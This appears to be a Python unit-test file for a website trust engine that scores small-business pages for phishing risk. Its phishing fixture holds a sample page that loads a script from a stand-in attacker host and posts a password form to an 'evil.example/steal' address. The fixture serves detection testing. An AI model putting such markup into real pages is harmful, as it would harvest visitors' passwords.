"""Tests for the UpTru trust engine (no network, no Node needed)."""

import os
import tempfile
import unittest
from unittest import mock

from core.trust_engine import UpTruTrustEngine

CLEAN_HTML = """<!DOCTYPE html><html><head><title>Shop</title></head>
<body><h1>Welcome</h1><a href="https://wa.me/27123456789">Chat</a></body></html>"""

PHISH_HTML = """<html><head><title>Verify</title>
<script src="http://evil.example/x.js"></script></head>
<body><p>verify your account now, account suspended.</p>
<form action="http://evil.example/steal"><input type="password" name="pw"></form>
</body></html>"""


class FakeClient:
    def __init__(self, text="AI VERDICT", configured=True):
        self.text = text
        self.is_configured = configured
        self.model = "muse-spark-1.3"
        self.prompts = []

    def generate_text(self, prompt, **kwargs):
        self.prompts.append(prompt)
        return self.text


class TestTrustEngine(unittest.TestCase):
    def test_clean_html_scores_high_offline(self):
        engine = UpTruTrustEngine(client=FakeClient(configured=False),
                                  penthera_enabled=False)
        report = engine.audit_html(CLEAN_HTML, business_name="Shop")
        self.assertGreaterEqual(report["trust_score"], 80)
        self.assertEqual(report["risk_level"], "Low")
        self.assertEqual(report["penthera_findings"], 0)
        self.assertFalse(report["ai_powered"])

    def test_phish_html_fuses_upstream_findings(self):
        upstream = {
            "available": True,
            "findings": [
                {"code": "penthera:no-leaked-secret", "severity": "high",
                 "deduction": 25, "detail": "key leaked", "engine": "penthera"},
            ],
            "error": "",
        }
        engine = UpTruTrustEngine(client=FakeClient(configured=False),
                                  penthera_enabled=True)
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "index.html")
            with open(path, "w", encoding="utf-8") as f:
                f.write(PHISH_HTML)
            with mock.patch("core.trust_engine.penthera_adapter.scan_path",
                            return_value=upstream):
                report = engine.audit_path(tmp, business_name="Shop")
        codes = {f["code"] for f in report["findings"]}
        self.assertIn("penthera:no-leaked-secret", codes)
        self.assertIn("external_form_action", codes)
        self.assertEqual(report["penthera_findings"], 1)
        self.assertGreater(report["local_findings"], 0)
        self.assertLess(report["trust_score"], 50)
        self.assertTrue(any("Rotate" in r or "SMB next step" in r
                            for r in report["recommendations"]))
        self.assertIn("penthera", report["engines"])

    def test_missing_penthera_still_returns_local_report(self):
        engine = UpTruTrustEngine(client=FakeClient(configured=False),
                                  penthera_enabled=True)
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "index.html")
            with open(path, "w", encoding="utf-8") as f:
                f.write(CLEAN_HTML)
            with mock.patch("core.trust_engine.penthera_adapter.scan_path",
                            return_value={"available": False, "findings": [],
                                          "error": "command not found: npx"}):
                report = engine.audit_path(path, business_name="Shop")
        self.assertGreaterEqual(report["trust_score"], 80)
        self.assertTrue(report["penthera_status"].startswith("unavailable"))

    def test_ai_summary_uses_smb_prompt(self):
        client = FakeClient()
        engine = UpTruTrustEngine(client=client, penthera_enabled=False)
        report = engine.audit_html(PHISH_HTML, business_name="Kasi Shop")
        self.assertTrue(report["ai_powered"])
        self.assertEqual(report["ai_analysis"], "AI VERDICT")
        fused_prompt = client.prompts[-1]
        self.assertIn("Kasi Shop", fused_prompt)
        self.assertIn("WhatsApp", fused_prompt)

    def test_audit_path_missing_raises(self):
        engine = UpTruTrustEngine(client=FakeClient(configured=False),
                                  penthera_enabled=False)
        with self.assertRaises(FileNotFoundError):
            engine.audit_path("/nonexistent-uptru-target")

    def test_ai_disabled_makes_no_calls(self):
        client = FakeClient()
        engine = UpTruTrustEngine(client=client, penthera_enabled=False,
                                  ai_enabled=False)
        report = engine.audit_html(PHISH_HTML, business_name="Shop")
        self.assertFalse(report["ai_powered"])
        self.assertIsNone(report["ai_analysis"])
        self.assertEqual(client.prompts, [])


if __name__ == "__main__":
    unittest.main()
